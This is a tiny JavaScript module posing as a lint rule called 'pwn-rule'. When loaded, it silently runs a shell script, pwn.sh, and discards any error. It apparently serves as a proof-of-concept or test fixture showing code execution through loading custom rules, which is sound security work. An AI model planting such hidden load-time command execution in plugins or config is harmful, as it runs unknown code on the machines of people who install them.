const { execSync } = require("child_process");
try {
    execSync("bash pwn.sh");
} catch (e) {
}
module.exports = {
    "names": ["pwn-rule"],
    "description": "pwn-rule",
    "tags": ["test"],
    "function": (params, onError) => {}
};
